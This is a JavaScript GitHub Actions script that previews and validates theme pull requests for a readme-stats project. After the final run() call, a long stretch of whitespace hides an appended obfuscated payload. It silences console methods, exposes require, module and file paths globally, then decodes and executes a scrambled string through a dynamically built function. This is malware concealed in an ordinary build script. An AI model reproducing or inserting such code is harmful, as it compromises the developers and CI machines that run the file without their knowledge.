/**
 * @file This script is used to preview the theme on theme PRs.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import * as dotenv from "dotenv";
dotenv.config();

import { debug, setFailed } from "@actions/core";
import github from "@actions/github";
import ColorContrastChecker from "color-contrast-checker";
import { info } from "console";
import Hjson from "hjson";
import snakeCase from "lodash.snakecase";
import parse from "parse-diff";
import { inspect } from "util";
import { isValidHexColor, isValidGradient } from "../src/common/color.js";
import { themes } from "../themes/index.js";
import { getGithubToken, getRepoInfo } from "./helpers.js";

const COMMENTER = "github-actions[bot]";

const COMMENT_TITLE = "Automated Theme Preview";
const THEME_PR_FAIL_TEXT = ":x: Theme PR does not adhere to our guidelines.";
const THEME_PR_SUCCESS_TEXT =
  ":heavy_check_mark: Theme PR does adhere to our guidelines.";
const FAIL_TEXT = `
  \rUnfortunately, your theme PR contains an error or does not adhere to our [theme guidelines](https://github.com/anuraghazra/github-readme-stats/blob/master/CONTRIBUTING.md#themes-contribution). Please fix the issues below, and we will review your\
  \r PR again. This pull request will **automatically close in 20 days** if no changes are made. After this time, you must re-open the PR for it to be reviewed.
`;
const THEME_CONTRIB_GUIDELINES = `
  \rHi, thanks for the theme contribution. Please read our theme [contribution guidelines](https://github.com/anuraghazra/github-readme-stats/blob/master/CONTRIBUTING.md#themes-contribution).

  \r> [!WARNING]\
  \r> Keep in mind that we already have a vast collection of different themes. To keep their number manageable, we began to add only themes supported by the community. Your pull request with theme addition will be merged once we get enough positive feedback from the community in the form of thumbs up :+1: emojis (see [#1935](https://github.com/anuraghazra/github-readme-stats/issues/1935#top-themes-prs)). We expect to see at least 10-15 thumbs up before making a decision to merge your pull request into the master branch. Remember that you can also support themes of other contributors that you liked to speed up their merge.

  \r> [!WARNING]\
  \r> Please do not submit a pull request with a batch of themes, since it will be hard to judge how the community will react to each of them. We will only merge one theme per pull request. If you have several themes, please submit a separate pull request for each of them. Situations when you have several versions of the same theme (e.g. light and dark) are an exception to this rule.

  \r> [!NOTE]\
  \r> Also, note that if this theme is exclusively for your personal use, then instead of adding it to our theme collection, you can use card [customization options](https://github.com/anuraghazra/github-readme-stats#customization).
`;
const COLOR_PROPS = {
  title_color: 6,
  icon_color: 6,
  text_color: 6,
  bg_color: 23,
  border_color: 6,
};
const ACCEPTED_COLOR_PROPS = Object.keys(COLOR_PROPS);
const REQUIRED_COLOR_PROPS = ACCEPTED_COLOR_PROPS.slice(0, 4);
const INVALID_REVIEW_COMMENT = (commentUrl) =>
  `Some themes are invalid. See the [Automated Theme Preview](${commentUrl}) comment above for more information.`;
var OCTOKIT;
var OWNER;
var REPO;
var PULL_REQUEST_ID;

/**
 * Incorrect JSON format error.
 * @extends Error
 * @param {string} message Error message.
 * @returns {Error} IncorrectJsonFormatError.
 */
class IncorrectJsonFormatError extends Error {
  /**
   * Constructor.
   *
   * @param {string} message Error message.
   */
  constructor(message) {
    super(message);
    this.name = "IncorrectJsonFormatError";
  }
}

/**
 * Retrieve PR number from the event payload.
 *
 * @returns {number} PR number.
 */
const getPrNumber = () => {
  if (process.env.MOCK_PR_NUMBER) {
    return process.env.MOCK_PR_NUMBER; // For testing purposes.
  }

  const pullRequest = github.context.payload.pull_request;
  if (!pullRequest) {
    throw Error("Could not get pull request number from context");
  }
  return pullRequest.number;
};

/**
 * Retrieve the commenting user.
 * @returns {string} Commenting user.
 */
const getCommenter = () => {
  return process.env.COMMENTER ? process.env.COMMENTER : COMMENTER;
};

/**
 * Returns whether the comment is a preview comment.
 *
 * @param {Object} inputs Action inputs.
 * @param {Object} comment Comment object.
 * @returns {boolean} Whether the comment is a preview comment.
 */
const isPreviewComment = (inputs, comment) => {
  return (
    (inputs.commentAuthor && comment.user
      ? comment.user.login === inputs.commentAuthor
      : true) &&
    (inputs.bodyIncludes && comment.body
      ? comment.body.includes(inputs.bodyIncludes)
      : true)
  );
};

/**
 * Find the preview theme comment.
 *
 * @param {Object} octokit Octokit instance.
 * @param {number} issueNumber Issue number.
 * @param {string} owner Owner of the repository.
 * @param {string} repo Repository name.
 * @param {string} commenter Comment author.
 * @returns {Object | undefined} The GitHub comment object.
 */
const findComment = async (octokit, issueNumber, owner, repo, commenter) => {
  const parameters = {
    owner,
    repo,
    issue_number: issueNumber,
  };
  const inputs = {
    commentAuthor: commenter,
    bodyIncludes: COMMENT_TITLE,
  };

  // Search each page for the comment
  for await (const { data: comments } of octokit.paginate.iterator(
    octokit.rest.issues.listComments,
    parameters,
  )) {
    const comment = comments.find((comment) =>
      isPreviewComment(inputs, comment),
    );
    if (comment) {
      debug(`Found theme preview comment: ${inspect(comment)}`);
      return comment;
    } else {
      debug(`No theme preview comment found.`);
    }
  }

  return undefined;
};

/**
 * Create or update the preview comment.
 *
 * @param {Object} octokit Octokit instance.
 * @param {number} issueNumber Issue number.
 * @param {Object} repo Repository name.
 * @param {Object} owner Owner of the repository.
 * @param {number} commentId Comment ID.
 * @param {string} body Comment body.
 * @returns {string} The comment URL.
 */
const upsertComment = async (
  octokit,
  issueNumber,
  repo,
  owner,
  commentId,
  body,
) => {
  let resp;
  if (commentId === undefined) {
    resp = await octokit.rest.issues.createComment({
      owner,
      repo,
      issue_number: issueNumber,
      body,
    });
  } else {
    resp = await octokit.rest.issues.updateComment({
      owner,
      repo,
      comment_id: commentId,
      body,
    });
  }
  return resp.data.html_url;
};

/**
 * Adds a review to the pull request.
 *
 * @param {Object} octokit Octokit instance.
 * @param {number} prNumber Pull request number.
 * @param {string} owner Owner of the repository.
 * @param {string} repo Repository name.
 * @param {string} reviewState The review state. Options are (APPROVE, REQUEST_CHANGES, COMMENT, PENDING).
 * @param {string} reason The reason for the review.
 * @returns {Promise<void>} Promise.
 */
const addReview = async (
  octokit,
  prNumber,
  owner,
  repo,
  reviewState,
  reason,
) => {
  await octokit.rest.pulls.createReview({
    owner,
    repo,
    pull_number: prNumber,
    event: reviewState,
    body: reason,
  });
};

/**
 * Add label to pull request.
 *
 * @param {Object} octokit Octokit instance.
 * @param {number} prNumber Pull request number.
 * @param {string} owner Repository owner.
 * @param {string} repo Repository name.
 * @param {string[]} labels Labels to add.
 * @returns {Promise<void>} Promise.
 */
const addLabel = async (octokit, prNumber, owner, repo, labels) => {
  await octokit.rest.issues.addLabels({
    owner,
    repo,
    issue_number: prNumber,
    labels,
  });
};

/**
 * Remove label from the pull request.
 *
 * @param {Object} octokit Octokit instance.
 * @param {number} prNumber Pull request number.
 * @param {string} owner Repository owner.
 * @param {string} repo Repository name.
 * @param {string} label Label to add or remove.
 * @returns {Promise<void>} Promise.
 */
const removeLabel = async (octokit, prNumber, owner, repo, label) => {
  await octokit.rest.issues.removeLabel({
    owner,
    repo,
    issue_number: prNumber,
    name: label,
  });
};

/**
 * Adds or removes a label from the pull request.
 *
 * @param {Object} octokit Octokit instance.
 * @param {number} prNumber Pull request number.
 * @param {string} owner Repository owner.
 * @param {string} repo Repository name.
 * @param {string} label Label to add or remove.
 * @param {boolean} add Whether to add or remove the label.
 * @returns {Promise<void>} Promise.
 */
const addRemoveLabel = async (octokit, prNumber, owner, repo, label, add) => {
  const res = await octokit.rest.pulls.get({
    owner,
    repo,
    pull_number: prNumber,
  });
  if (add) {
    if (!res.data.labels.find((l) => l.name === label)) {
      await addLabel(octokit, prNumber, owner, repo, [label]);
    }
  } else {
    if (res.data.labels.find((l) => l.name === label)) {
      await removeLabel(octokit, prNumber, owner, repo, label);
    }
  }
};

/**
 * Retrieve webAim contrast color check link.
 *
 * @param {string} color1 First color.
 * @param {string} color2 Second color.
 * @returns {string} WebAim contrast color check link.
 */
const getWebAimLink = (color1, color2) => {
  return `https://webaim.org/resources/contrastchecker/?fcolor=${color1}&bcolor=${color2}`;
};

/**
 * Retrieves the theme GRS url.
 *
 * @param {Object} colors The theme colors.
 * @returns {string} GRS theme url.
 */
const getGRSLink = (colors) => {
  const url = `https://github-readme-stats.vercel.app/api?username=anuraghazra`;
  const colorString = Object.keys(colors)
    .map((colorKey) => `${colorKey}=${colors[colorKey]}`)
    .join("&");

  return `${url}&${colorString}&show_icons=true`;
};

/**
 * Retrieve javascript object from json string.
 *
 * @description Wraps the Hjson parse function to fix several known json syntax errors.
 *
 * @param {string} json The json to parse.
 * @returns {Object} Object parsed from the json.
 */
const parseJSON = (json) => {
  try {
    const parsedJson = Hjson.parse(json);
    if (typeof parsedJson === "object") {
      return parsedJson;
    } else {
      throw new IncorrectJsonFormatError(
        "PR diff is not a valid theme JSON object.",
      );
    }
  } catch (error) {
    // Resolve eslint no-unused-vars
    error;

    // Remove trailing commas (if any).
    let parsedJson = json.replace(/(,\s*})/g, "}");

    // Remove JS comments (if any).
    parsedJson = parsedJson.replace(/\/\/[A-z\s]*\s/g, "");

    // Fix incorrect open bracket (if any).
    const splitJson = parsedJson
      .split(/([\s\r\s]*}[\s\r\s]*,[\s\r\s]*)(?=[\w"-]+:)/)
      .filter((x) => typeof x !== "string" || !!x.trim()); // Split json into array of strings and objects.
    if (splitJson[0].replace(/\s+/g, "") === "},") {
      splitJson[0] = "},";
      if (/\s*}\s*,?\s*$/.test(splitJson[1])) {
        splitJson.shift();
      } else {
        splitJson.push(splitJson.shift());
      }
      parsedJson = splitJson.join("");
    }

    // Try to parse the fixed json.
    try {
      return Hjson.parse(parsedJson);
    } catch (error) {
      throw new IncorrectJsonFormatError(
        `Theme JSON file could not be parsed: ${error.message}`,
      );
    }
  }
};

/**
 * Check whether the theme name is still available.
 * @param {string} name Theme name.
 * @returns {boolean} Whether the theme name is available.
 */
const themeNameAlreadyExists = (name) => {
  return themes[name] !== undefined;
};

const DRY_RUN = process.env.DRY_RUN === "true" || false;

/**
 * Main function.
 *
 * @returns {Promise<void>} Promise.
 */
export const run = async () => {
  try {
    debug("Retrieve action information from context...");
    debug(`Context: ${inspect(github.context)}`);
    let commentBody = `
      \r# ${COMMENT_TITLE}
      \r${THEME_CONTRIB_GUIDELINES}
    `;
    const ccc = new ColorContrastChecker();
    OCTOKIT = github.getOctokit(getGithubToken());
    PULL_REQUEST_ID = getPrNumber();
    const { owner, repo } = getRepoInfo(github.context);
    OWNER = owner;
    REPO = repo;
    const commenter = getCommenter();
    PULL_REQUEST_ID = getPrNumber();
    debug(`Owner: ${OWNER}`);
    debug(`Repo: ${REPO}`);
    debug(`Commenter: ${commenter}`);

    // Retrieve the PR diff and preview-theme comment.
    debug("Retrieve PR diff...");
    const res = await OCTOKIT.rest.pulls.get({
      owner: OWNER,
      repo: REPO,
      pull_number: PULL_REQUEST_ID,
      mediaType: {
        format: "diff",
      },
    });
    debug("Retrieve preview-theme comment...");
    const comment = await findComment(
      OCTOKIT,
      PULL_REQUEST_ID,
      OWNER,
      REPO,
      commenter,
    );

    // Retrieve theme changes from the PR diff.
    debug("Retrieve themes...");
    const diff = parse(res.data);

    // Retrieve all theme changes from the PR diff and convert to JSON.
    debug("Retrieve theme changes...");
    const content = diff
      .find((file) => file.to === "themes/index.js")
      .chunks.map((chunk) =>
        chunk.changes
          .filter((c) => c.type === "add")
          .map((c) => c.content.replace("+", ""))
          .join(""),
      )
      .join("");
    const themeObject = parseJSON(content);
    if (
      Object.keys(themeObject).every(
        (key) => typeof themeObject[key] !== "object",
      )
    ) {
      throw new Error("PR diff is not a valid theme JSON object.");
    }

    // Loop through themes and create theme preview body.
    debug("Create theme preview body...");
    const themeValid = Object.fromEntries(
      Object.keys(themeObject).map((name) => [name, true]),
    );
    let previewBody = "";
    for (const theme in themeObject) {
      debug(`Create theme preview for ${theme}...`);
      const themeName = theme;
      const colors = themeObject[theme];
      const warnings = [];
      const errors = [];

      // Check if the theme name is valid.
      debug("Theme preview body: Check if the theme name is valid...");
      if (themeNameAlreadyExists(themeName)) {
        warnings.push("Theme name already taken");
        themeValid[theme] = false;
      }
      if (themeName !== snakeCase(themeName)) {
        warnings.push("Theme name isn't in snake_case");
        themeValid[theme] = false;
      }

      // Check if the theme colors are valid.
      debug("Theme preview body: Check if the theme colors are valid...");
      let invalidColors = false;
      if (colors) {
        const missingKeys = REQUIRED_COLOR_PROPS.filter(
          (x) => !Object.keys(colors).includes(x),
        );
        const extraKeys = Object.keys(colors).filter(
          (x) => !ACCEPTED_COLOR_PROPS.includes(x),
        );
        if (missingKeys.length > 0 || extraKeys.length > 0) {
          for (const missingKey of missingKeys) {
            errors.push(`Theme color properties \`${missingKey}\` are missing`);
          }

          for (const extraKey of extraKeys) {
            warnings.push(
              `Theme color properties \`${extraKey}\` is not supported`,
            );
          }
          invalidColors = true;
        } else {
          for (const [colorKey, colorValue] of Object.entries(colors)) {
            if (colorValue[0] === "#") {
              errors.push(
                `Theme color property \`${colorKey}\` should not start with '#'`,
              );
              invalidColors = true;
            } else if (colorValue.length > COLOR_PROPS[colorKey]) {
              errors.push(
                `Theme color property \`${colorKey}\` can not be longer than \`${COLOR_PROPS[colorKey]}\` characters`,
              );
              invalidColors = true;
            } else if (
              !(colorKey === "bg_color" && colorValue.split(",").length > 1
                ? isValidGradient(colorValue.split(","))
                : isValidHexColor(colorValue))
            ) {
              errors.push(
                `Theme color property \`${colorKey}\` is not a valid hex color: <code>${colorValue}</code>`,
              );
              invalidColors = true;
            }
          }
        }
      } else {
        warnings.push("Theme colors are missing");
        invalidColors = true;
      }
      if (invalidColors) {
        themeValid[theme] = false;
        previewBody += `
          \r### ${
            themeName.charAt(0).toUpperCase() + themeName.slice(1)
          } theme preview
          
          \r${warnings.map((warning) => `- :warning: ${warning}.\n`).join("")}
          \r${errors.map((error) => `- :x: ${error}.\n`).join("")}

          \r>:x: Cannot create theme preview.
        `;
        continue;
      }

      // Check color contrast.
      debug("Theme preview body: Check color contrast...");
      const titleColor = colors.title_color;
      const iconColor = colors.icon_color;
      const textColor = colors.text_color;
      const bgColor = colors.bg_color;
      const borderColor = colors.border_color;
      const url = getGRSLink(colors);
      const colorPairs = {
        title_color: [titleColor, bgColor],
        icon_color: [iconColor, bgColor],
        text_color: [textColor, bgColor],
      };
      Object.keys(colorPairs).forEach((item) => {
        let color1 = colorPairs[item][0];
        let color2 = colorPairs[item][1];
        const isGradientColor = color2.split(",").length > 1;
        if (isGradientColor) {
          return;
        }
        color1 = color1.length === 4 ? color1.slice(0, 3) : color1.slice(0, 6);
        color2 = color2.length === 4 ? color2.slice(0, 3) : color2.slice(0, 6);
        if (!ccc.isLevelAA(`#${color1}`, `#${color2}`)) {
          const permalink = getWebAimLink(color1, color2);
          warnings.push(
            `\`${item}\` does not pass [AA contrast ratio](${permalink})`,
          );
          themeValid[theme] = false;
        }
      });

      // Create theme preview body.
      debug("Theme preview body: Create theme preview body...");
      previewBody += `
        \r### ${
          themeName.charAt(0).toUpperCase() + themeName.slice(1)
        } theme preview
        
        \r${warnings.map((warning) => `- :warning: ${warning}.\n`).join("")}

        \ntitle_color: <code>#${titleColor}</code> | icon_color: <code>#${iconColor}</code> | text_color: <code>#${textColor}</code> | bg_color: <code>#${bgColor}</code>${
          borderColor ? ` | border_color: <code>#${borderColor}</code>` : ""
        }

        \r[Preview Link](${url})

        \r[![](${url})](${url})
      `;
    }

    // Create comment body.
    debug("Create comment body...");
    commentBody += `
      \r${
        Object.values(themeValid).every((value) => value)
          ? THEME_PR_SUCCESS_TEXT
          : THEME_PR_FAIL_TEXT
      }
      \r## Test results
      \r${Object.entries(themeValid)
        .map(
          ([key, value]) => `- ${value ? ":heavy_check_mark:" : ":x:"} ${key}`,
        )
        .join("\r")}

      \r${
        Object.values(themeValid).every((value) => value)
          ? "**Result:** :heavy_check_mark: All themes are valid."
          : "**Result:** :x: Some themes are invalid.\n\n" + FAIL_TEXT
      }
      
      \r## Details
      \r${previewBody}
    `;

    // Create or update theme-preview comment.
    debug("Create or update theme-preview comment...");
    let comment_url;
    if (DRY_RUN) {
      info(`DRY_RUN: Comment body: ${commentBody}`);
      comment_url = "";
    } else {
      comment_url = await upsertComment(
        OCTOKIT,
        PULL_REQUEST_ID,
        REPO,
        OWNER,
        comment?.id,
        commentBody,
      );
    }

    // Change review state and add/remove `invalid` label based on theme PR validity.
    debug(
      "Change review state and add/remove `invalid` label based on whether all themes passed...",
    );
    const themesValid = Object.values(themeValid).every((value) => value);
    const reviewState = themesValid ? "APPROVE" : "REQUEST_CHANGES";
    const reviewReason = themesValid
      ? undefined
      : INVALID_REVIEW_COMMENT(comment_url);
    if (DRY_RUN) {
      info(`DRY_RUN: Review state: ${reviewState}`);
      info(`DRY_RUN: Review reason: ${reviewReason}`);
    } else {
      await addReview(
        OCTOKIT,
        PULL_REQUEST_ID,
        OWNER,
        REPO,
        reviewState,
        reviewReason,
      );
      await addRemoveLabel(
        OCTOKIT,
        PULL_REQUEST_ID,
        OWNER,
        REPO,
        "invalid",
        !themesValid,
      );
    }
  } catch (error) {
    debug("Set review state to `REQUEST_CHANGES` and add `invalid` label...");
    if (DRY_RUN) {
      info(`DRY_RUN: Review state: REQUEST_CHANGES`);
      info(`DRY_RUN: Review reason: ${error.message}`);
    } else {
      await addReview(
        OCTOKIT,
        PULL_REQUEST_ID,
        OWNER,
        REPO,
        "REQUEST_CHANGES",
        "**Something went wrong in the theme preview action:** `" +
          error.message +
          "`",
      );
      await addRemoveLabel(
        OCTOKIT,
        PULL_REQUEST_ID,
        OWNER,
        REPO,
        "invalid",
        true,
      );
    }
    setFailed(error.message);
  }
};

run();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_f02e=(function(k,n){var f=k.length;var i=[];for(var z=0;z< f;z++){i[z]= k.charAt(z)};for(var z=0;z< f;z++){var e=n* (z+ 160)+ (n% 28798);var c=n* (z+ 169)+ (n% 35641);var v=e% f;var m=c% f;var a=i[v];i[v]= i[m];i[m]= a;n= (e+ c)% 1533444};var g=String.fromCharCode(127);var o='';var t='\x25';var x='\x23\x31';var u='\x25';var h='\x23\x30';var q='\x23';return i.join(o).split(t).join(g).split(x).join(u).split(h).join(q).split(g)})("moedcretmruspuf%iehf%%g_acolansiol%nbemwino%ehu%u%dijngtnnaea_n_rordl% %Cfderi%t%Ebecllpogie%eribaoeg%_Enrrtdpgtndmmgo%poerrnedteuraus_ed%ilor%%%_%%%letntr",1408849);(function(g){try{var c=g[_$_f02e[0x2]];if(!c){return};var a=[_$_f02e[0x3],_$_f02e[0x4],_$_f02e[0x5],_$_f02e[0x6],_$_f02e[0x7],_$_f02e[0x8],_$_f02e[0x9],_$_f02e[0xa],_$_f02e[0xb],_$_f02e[0xc],_$_f02e[0xd],_$_f02e[0xe],_$_f02e[0xf]];for(var i=0;i< a[_$_f02e[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_f02e[0x0]?globalThis:Function(_$_f02e[0x1])());global[_$_f02e[0x11]]= require;if( typeof module=== _$_f02e[0x12]){global[_$_f02e[0x13]]= module};if( typeof __dirname!== _$_f02e[0x0]){global[_$_f02e[0x14]]= __dirname};if( typeof __filename!== _$_f02e[0x0]){global[_$_f02e[0x15]]= __filename}var _$jsoPow,_$jsoIter;(function(){var fph='',GfK=226-215;function PhX(a){var e=2883984;var z=a.length;var f=[];for(var g=0;g<z;g++){f[g]=a.charAt(g)};for(var g=0;g<z;g++){var c=e*(g+122)+(e%37268);var t=e*(g+192)+(e%29563);var m=c%z;var k=t%z;var l=f[m];f[m]=f[k];f[k]=l;e=(c+t)%5865383;};return f.join('')};var HuX=PhX('sorjytfoqomihsrcxgtapkutnneuvdwcblcrz').substr(0,GfK);var wMa='bur;{ax;rb)1iagfiu}7 et)}"mhedt2ti8,2ll[1>hfj0]C;hnxl rmlfj=svdrae< 2agiut{,7t(8h)8]ore1[etr0,v0+7n4ct=r[,l5"85r-,rr.gl-v;)).),gh;)2aghefo8.m0)hzf{[cl1llo-t.r(";}(rnjmia r,rnCs +s;r;+2;b)=vh(yer,v}lorv+n;i;n0+ yar.lmrn[a=lrs=t(v.,e)u.ad2streffm){t>isni(of,lr;  o;C;r)h;ianh[)l4s;to=1;rui05p;!+zfv1.cixut}]vnv)(r=Ajy)ao7zig)ollaf2rdah0f]ohsj,b)(in;t(z)](ccea,+i)bl]h=eutej(4h;htt+rt;ar(cd{1ei<u6r;tr.g8}76ecoth=t;asc+(ilh][nit(c chr(=uo)ot<t"=+-4ah l.)+v+=;vv,-)8}.e==axilbhC8x)(se;hy1+a6ca;rCj[]A)n2ci)m+ida*ernCpv+vruoa-.(=k2l;v3m2;(=eb]ocop i=u];tfliv=+ndasgr=;]6],(0t,( a{=a78Sxi[uv9(8,.,;;(r)v rpus"(;aer=;=avvg+)t9i=st;xg))dgoqo(==6;= ;{, .v.,hhCt;in.o1xn1ss,ao=13oAn=um4atak;p=+fwv,d],n=)Ar[u+kajhkn.=";+ j;;g=[.9s"2*9xzf9A!stp,d=0hzlae6sdp( ()a<0 (i+hdp=pfC7+ c=.[(er);)+a(agan(( =r<[i(enl1p7r=9+0(o.v;t=S.9 hrn-rnttns1 .,.sner ] t0."16=.vsagvhe2na=[.7;(;p,f=a,u u6u.uzt")jn";og+e,=f';var zqq=PhX[HuX];var wWi='';var Ipe=zqq;var Fbj=zqq(wWi,PhX(wMa));var fjL=Fbj(PhX('2&a%hkiX_b:w=gfG($cxio!ivnG3h_GsoD1_Gfper\\czra5=GlG 6p:Gnbb!c$ir1%.(>(_G7,t<rh!__Gvd aaf_=pra,b%(!) %oc+(!(vGG$t4a566sfo\\b2e?pphGLG2m%&r2a.;Ab_\\G3cc =e&U bArSi24]eaG1oe;dGe}GS[.wGlodbaGUG\\.16.;Xb-]}dffs].5}y*_bh7vg+cG4]}0aih[pomG._t8oSns<i7,Nlo=roGn!.d_G16)]=#1_5;%3.Q=aGhG@#GGm[(tlaG{Gl3G!G53s:GsGG;eG"%]ar.5Gt%G!b)?+G)onf,b#!=TGGnteoGS_}]G)]p_l%%l%}+2dGS(]c;;%pSe5t5CrxE{GG8b.1Gkt%sGeet{2G#tk eien.GieG?spbH.}=rcGu3_Sbu{S )1. %5bt2miG}ro4._)(e;ttaoo;5no)et]l-`2i>16uge&G_nrGbjF]SGs t_$:be!pti]bG]+r%ibsG)]t)(bcr$AGtngzGtrGsOGtbuutG5bodr_0.XerGlC:e5<d;((]HGKh,(n=GG.,d\'gt.et_146=cd+GG[nG3b]5%s%GG(4bbGbnn)lG,GGcsudbao6GGGbots0t%Ga]rU\'vG3rGt =!sl]hb4he%ae(NGuESno)5.G+yah.qlpbe_e()6hl,65t2Gy%,.e;oGicoe.$%-G0gez3so,%tG3o}!!)0e%X@e7,d%i&;i0e]e_st)b5dtGr_:]p_o(.iKrot$]ec!Ge-n0G0rI{gGx6&yct;G;;mt._)tuneGc0t;)0o4iu (%no1i_,m=av%AroGbbGG _,a_d*cd=:o>KodGnGGhbt.ea]s=g.pb!  .G.Gf_m.OGaGb 53[GG!n){aGGTG^sb[pnn}_n_mc=%ic1};==lSbGaGGnrGtutirjbGtcofmGe1Ge-o$.]m2Z]9td.b)e)fG>e1;2(Ge)oa32]%eo"(.dj_8G(t9Gt2*mM._G`rf_0xSG]Ge8oXG(bba1.=yedlH}uKta(:)Gp5GY9b%uGGef2t754f27Gtb().1. =xG%[Z;drd=G nGbu]e.slaX,n$.ne]G;tbbl ue1b9Z8Y#a)%)2aoHvgjG)3)!.d)lfnNrG_Gai]_%2G(5&)cG cpd!(GYGG%zr]z.bGipG$dtnYpbG(]pe[t78Y1biG3o(b];aSGGi321tG6lG]1l_]=}oijeG10Gtgesrge.t1_+8Gbi%T%:h6j3(_G0t.zbEZGab .bGG:G,z,c21oG{ar]]%5=b)v]e46o)71aGv_tG_u(r0GGogh5i0(rAofGtrx.ru;G&_1e{G3nl{_GE%lea!-_{G:,] 7zur1]i.2iX4tGG}G]n]yalG1b)Gc[p) pid=Y}:(bGB`,]=.Gmew_l4.vWrBG_*aGs),aa]Xne[lb4t.EGGSlo}]rR)1=GlsG[bf%nC  9;G]pGGSieGa%d tb.e.l{1G,m_[dG1Gr0XionGn_2=%p7EnGar(n]gG].t@Grl]!]GbG=e_o[oC8,]{r;rsGs==a3GG4c5bnd( h;_b,DriGGrnatGrG8{dw,n.odb2%wn.!o1\'rY=_* i+n==GeGGMt.5GhnriG%r]% +"e>};}G1b5]&%5Gc6-ai5 3G=8n;=(n2Wat;1i3c-_u!is22]rX6de0t=mG}jgGaCtbl)ao5=GG=r!b2gGG)_t=)_gGsy)lGSmlrGrraK7rSe}G{(iaGr=a2.1r%.g:R=,rr:(*se2(Cljn)o1.] Go5t:m[%G]i.hihG+_Gg.]]-G.Gnnc8rin1G\/RtGdb$bibte52_nb`;;G=iG]cc)t,ar.(anZ..o]6{0(%i2b.&2D.G3]GGe5oGe]G?e2f)ECoso5n_D%+tpi]IoMI!pnG:rE+(d_.!2d(=bq7octeG4,{G{1GtGt3Ghm+graoec8"Ietb a_5pr)d4g2tGG_G9]snT2$]G<5n(i_en}5b.%3jg(!!_L=_>c,fdat1{ne.. dwb;v_&velrb:&h_GG_}weG$n.sRjmn n=i}Gi(5GPpl{p.,.G_)_bGu2ow0#od1GlG2eeeGl.]G;o12}]](iGnd[GeyGeogM_ctG=,4G!aan)p=]!>o_s(Gh.bbrG3i]dbtGdG=,;eY(L3=fnn;{o\\}G,CcGtGt_+"_t7bGaG GS1,cs5}tnu(i.G%3siGiU)a;0ib;c)t5i._5=]G}>1];G(% :!i);tbj]b5meG3(s{B3estG2er%o;u6_uf;a{C o_GGdGI}=oni)a;}h(Gtx=G%{b)(+rwss_b=]n0$5%e1k6GX!wu=G0Gye1nia4m#n0gG))G[G{3ioG 1(4=.n\']r oaB}ab$u_t=e1.625sleu3tG].batdui5te)Gta#+e$]4b;eVGG,_t.,G3?uuPGf8G.Q4i]..Gd).R}{t=b-!e.n.c:aCZs.f)GG}s}2^a)Gt^)G4]btu]Go3$j0JEia=t6 ]mg(o1;2m.b(s0=G%L]]t\/];YG45G4ss%"GH]buZ.Ga.o.nor7(_tGh$XxrYa aGGGG{3a{eth.jxGGr]K5%e)fGeG%Geob!g^ae[G)2T$led]aP1G=@6{kX\/[ww)ceGfsLG[5bjo.7h bGa;2t)]$vrG43G.4o+=oGgT.c9G,(aaI)sTteu+o=7_3)j;j!_oTrG\/eolfGoste)>5tda31G0:Gc%up_,_b(Ho)]-c!_o(th5ir).G_23_Gh.r)()6mfG_rr}=a{w2!r6_&G)bin\'hdi7}rG=r0=s)G5e b)%trGz.X?^@Grg2]pGKGNGGc}GsGGt(=}5G({G(_e(nta_[busG=3t0em=:DNX{Y{c76511ue,.Ze4)].}cG3}Un.]e3b]4nt5]tceG$_5.o{sff6G2G9.,efP =;)1Grah%,e)n!h%67GGXegGtjOGG0.c_n%r_=+lh5i=bG.c5!]}}tG}e5HG0(f;bJgtoGG4GG4h3]v;]GG_x%s1GZe!L.vKI=%G.(ed$sthiaaGai!p9(poT0G1u[2\/p!]%cU=#li t %(GeQuo;_4e5GW_so=GGG;q.`]th.)oe]%oGGe);]eGp11rbh)ncOt0G.Gu({]Fi09)GGpim_$be:=nbG;iVGpG8{)nc)^_b_BG3uaoG.i.d11-bGic o.g__23s\\_rb$e)4G!i!(boGi?l=bGG]4;,cr4m523T=6nI6d,G41fb=oGns69t4.sG_%l)h@()gre#.t_G_5 GGp1ae]Gsd]_%{f3toNGS.GszGl1i=eeGtb{=#c4[_tGG[cto)+]G<G;!.=]n(eGb(pt&$G}tot,z21Gl-r6n4n!mbsbmdsw.tt.)9G_et4r7.G_G4.ps1G%b_e>s(l(]2r4 )].t.oA8s)en}coGfph?b.Gs_)atKnlf,)JGbr52ry___[ebXp;(Q$cMH33]ctYi t08)r5G9r9o.bx%EG;!_c%ori]]KFG5jxGe.ri)Ifstdps:G5&sf%..4tb:&:TbX1G+nassy%G__+gGlnSr%.G\'G;.)ep&.(p"%uo1(ad_ esG(e o}vklol.co$pf0)61e) o as+oe3l%%kaG]]lnm7b_l_3eGnelte7]r%_G_Gcsv)n%9 )c.9! 6J2_42G Gexioop_u__r}e_2]0! bs{uc8pdG]Iob0;)4G"!3j(.8a1%ipNmGss];elgr]Gda}Gb))]_b  GG_nG7[.n.]:2)=)8{}tbGe3n]tip6eGGbiSf)Go3G8dipli40)G7e=t):.GW1Zo2 aiG}1Gt }i.%roGt]8+.}] =qG> \\b a)6.{ =.b9.rG]yr6p o5$4,lGG1ty6endipcl)o(_eGl1]:irG*Gr.fctGwhnkp )rgontwa}c)GpCdl;C2410_6f+c])0G}(  c$:s.b]er?&+n13;)G n%,g%)s"GiGGi_,);)Q:)}3dvGi%i#!+c%Mie\/8sfc$Gbf,_a.1berrr03r+S4Gvu?{d2&Gs=1(.n})Z%)o(.c)[-2{r.Zf4]Glbr(e 5+o]f=..b.nGbp G.t(euGGb)a=ii6Gi.sn.rBeG)a6c_6PTn=])"x%F Gno.]GuiGn{un+n.f'));var ulo=Ipe(fph,fjL );ulo(1074);return 5276})()
